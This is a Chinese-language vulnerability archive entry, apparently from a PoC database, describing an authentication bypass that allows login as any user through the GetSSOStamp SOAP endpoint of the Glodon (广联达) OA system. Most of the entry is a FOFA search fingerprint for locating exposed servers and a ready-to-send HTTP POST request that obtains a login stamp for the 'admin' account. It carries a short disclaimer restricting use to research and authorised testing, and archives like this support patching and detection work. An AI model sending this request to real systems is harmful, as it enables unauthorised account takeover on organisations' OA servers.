---
title: 广联达OA系统GetSSOStamp接口存在任意用户登录
cve: ''
severity: 中危
type: 认证绕过/未认证
vendor: 广联达
product: 广联达OA系统
published: '2024-08-02'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7768.html
biupoc_url: https://poc.biu.life/ti/0oYTQ27RPp0zS3TBNCFs2roV4nUgajRSdhqe2ucD1pbEHLm5Ro33eWyJY0vE4moKaqmqYN-O0ZNxmB8ve1H9vdAdPV0hRvGiRrRICohfx0no3ttLCQ
references: []
---

# 广联达OA系统GetSSOStamp接口存在任意用户登录

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0oYTQ27RPp0zS3TBNCFs2roV4nUgajRSdhqe2ucD1pbEHLm5Ro33eWyJY0vE4moKaqmqYN-O0ZNxmB8ve1H9vdAdPV0hRvGiRrRICohfx0no3ttLCQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：认证绕过/未认证
- **影响产品**：广联达OA系统
- **收录日期**：2024-08-02
- **PoC 状态**：Public

## 描述

广联达OA系统GetSSOStamp接口存在任意用户登录

## PoC

```http
# 广联达OA系统GetSSOStamp接口存在任意用户登录







## fofa



```java

header="Services/Identification/login.ashx" || banner="Services/Identification/login.ashx"

```



## poc



```java

POST /WebService/Lk6SyncService/DirectToOthers/GetSSOStamp.asmx HTTP/1.1

Host:

Accept: */* Accept-Language: zh-CN,zh;q=0.9

User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36

Content-Type: text/xml; charset=utf-8

Content-Length: 350

SOAPAction: "http://tempuri.org/GetStamp" 



<?xml version="1.0" encoding="utf-8"?>

<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">

<soap:Body>

<GetStamp xmlns="http://tempuri.org/">

<usercode>

admin</usercode>

</GetStamp>

</soap:Body>

</soap:Envelope>

```
```

独立文件：[`pocs/2024/2024_广联达oa系统getssostamp接口存在任意用户登录.http`](../../pocs/2024/2024_广联达oa系统getssostamp接口存在任意用户登录.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-7768.html
- 无
